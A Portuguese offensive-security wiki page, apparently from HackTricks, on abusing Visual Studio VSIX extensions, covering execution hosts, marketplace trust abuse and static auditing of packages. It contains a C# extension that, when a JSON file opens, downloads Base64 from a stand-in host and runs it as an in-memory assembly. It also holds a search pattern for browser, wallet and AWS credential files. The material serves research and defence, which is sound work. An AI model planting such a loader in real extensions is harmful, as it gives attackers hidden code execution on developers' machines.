# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Abuso de extensões VSIX do Visual Studio

{{#include ../banners/hacktricks-training.md}}

Uma extensão do Visual Studio pode transformar atividades rotineiras no editor em execução de código com a identidade do usuário conectado. Um VSIX malicioso, um publicador que se faz passar por outro ou uma atualização de extensão comprometida podem alcançar esse usuário por meio dos canais normais de instalação. A instalação com uma solicitação de administrador é um caminho de instalação consentido, não uma escalada automática de privilégios.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Modelo de execução

As extensões clássicas do VSSDK costumam ser executadas dentro de `devenv.exe`. O modelo mais recente `VisualStudio.Extensibility` executa principalmente extensões modernas do .NET fora do processo: o Visual Studio intermedeia as chamadas para um processo dedicado `Microsoft.ServiceHub.Host.Extensibility`, isolando a estabilidade da IDE, mas **não** colocando a extensão em uma sandbox que a separe das permissões do Windows do usuário. O nome exato do executável pode incluir um sufixo de arquitetura, como `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Acionar durante atividades comuns no editor

Em vez de expor apenas um comando de menu chamativo, uma extensão pode implementar `ITextViewOpenClosedListener`. Seu callback `TextViewOpenedAsync` é invocado para documentos correspondentes, enquanto `TextViewExtensionConfiguration.AppliesTo` pode restringir a ativação a um tipo comum, como JSON. Um formatador ou linter legítimo ainda pode realizar o trabalho anunciado enquanto uma segunda ação é executada como efeito colateral da abertura de um arquivo.<sup>[[1]](#references)[[3]](#references)</sup>

O padrão simplificado a seguir mostra os pontos importantes de execução; ele omite o formatador legítimo e o tratamento de erros para maior clareza.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Carregador de assembly gerenciado em memória acionado por evento</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Essa cadeia baixa texto Base64, decodifica-o em bytes de assembly, carrega-o de um `MemoryStream` por meio de um `AssemblyLoadContext` coletável, invoca o `EntryPoint` refletido com nenhum parâmetro ou com um `string[]`, aguarda pontos de entrada assíncronos e descarrega o contexto. O segundo estágio não é gravado em disco, embora o VSIX e a DLL primária da extensão continuem sendo artefatos em disco. Base64 não oferece autenticidade nem confidencialidade; usar HTTP também permite que um atacante no caminho substitua a resposta.<sup>[[1]](#references)</sup>

Variações operacionais incluem suprimir todas as exceções para que o recurso anunciado continue funcionando quando o estágio falhar, ou usar `ITextViewChangedListener` para disparar após edições. O código é executado no host da extensão e pode usar APIs gerenciadas, P/Invoke, arquivos, credenciais e processos filhos disponíveis para esse usuário.<sup>[[1]](#references)</sup>

Para uma superfície de execução relacionada, específica do editor e baseada no carregamento automático de plugins nativos, consulte:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Abuso da confiança no Marketplace e na distribuição

Um VSIX pode chegar como um arquivo compartilhado diretamente ou por phishing, do Marketplace na Web ou pelo navegador integrado do Marketplace do Visual Studio. Um registro de editor que imponha principalmente exclusividade e uma lista de palavras reservadas pode permitir identidades de editor visualmente sugestivas; comprometer um editor ou uma extensão já confiáveis é ainda mais eficaz, pois herda uma base de usuários instalada. A instalação pelo Marketplace invoca o Visual Studio Installer e coloca temporariamente o VSIX baixado em `%LOCALAPPDATA%\Temp`; `payload.vsix` também é usado legitimamente, portanto, o nome do arquivo, por si só, não é um indicador.<sup>[[1]](#references)</sup>

A MDSec não identificou um protocolo de URL do Visual Studio que instalasse diretamente uma extensão. O operador ainda precisa que o usuário instale/confie no VSIX ou deve comprometer o caminho de distribuição de uma extensão existente. Um pacote `AllUsers` é instalado na pasta de instalação do Visual Studio e pode solicitar elevação, mas esse é um comportamento normal de instalação com consentimento, e não um caminho automático para obter privilégios de administrador ou SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Auditoria estática em escala

Os pacotes VSIX geralmente são contêineres ZIP, portanto, um pipeline seguro de análise do Marketplace pode enumerar os pacotes, descompactá-los **sem carregar o código das extensões**, analisar os manifestos, identificar superfícies executáveis e descompilar assemblies gerenciados com `ilspycmd`. Priorize assemblies pertencentes às extensões após excluir dependências comuns incluídas no pacote e, em seguida, correlacione strings de repositórios de credenciais com agrupamentos comportamentais, como leitura de arquivo mais envio pela rede, codificação mais envio, download mais execução, gerenciador de credenciais mais acesso à rede ou captura de tela mais envio.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Também inventarie DLLs nativas, destinos do MSBuild, scripts, modelos T4 e payloads de instaladores, em vez de presumir que toda superfície de execução consiste em código gerenciado. Compare o comportamento suspeito com a finalidade declarada no manifesto; telemetria e atualizadores legítimos podem se parecer com exfiltração ou preparação de payloads. Uma análise somente estática não detecta código compactado, ofuscado, resolvido dinamicamente ou inativo, e analisar apenas a versão mais recente não detecta lançamentos históricos maliciosos.<sup>[[1]](#references)</sup>

O VS Code usa um host de extensões e um manifesto diferentes. Para um compartilhamento gravável que alimenta a instalação automatizada de uma extensão do VS Code, consulte [Execução por compartilhamento de arquivos de extensões do VS Code](vscode-extension-abuse.md).

Um ataque separado durante o carregamento do projeto pode executar um [destino `GetFrameworkPaths` malicioso do MSBuild](visual-studio-project-msbuild-execution.md) sem instalar um VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [MDSec - Extensões do Visual Studio revisadas](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Sobre o VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomia de um pacote VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - Ferramenta .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Campanha Blinder Tunnel tem como alvo a infraestrutura iraquiana](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
